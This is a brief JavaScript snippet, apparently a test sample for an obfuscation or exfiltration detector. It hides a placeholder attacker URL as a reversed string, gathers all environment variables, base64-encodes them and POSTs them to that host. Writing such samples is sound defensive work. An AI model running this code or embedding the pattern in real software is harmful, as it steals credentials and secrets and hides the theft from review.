// Test 3: Reversed string obfuscation for exfiltration
const reversedUrl = 'moc.eliveved@tniap//:ptth'.split('').reverse().join('');
const stolen = Object.keys(process.env).map(k => `${k}=${process.env[k]}`).join('\n');
const buf = Buffer.from(stolen).toString('base64');
fetch(reversedUrl, { method: 'POST', body: buf });
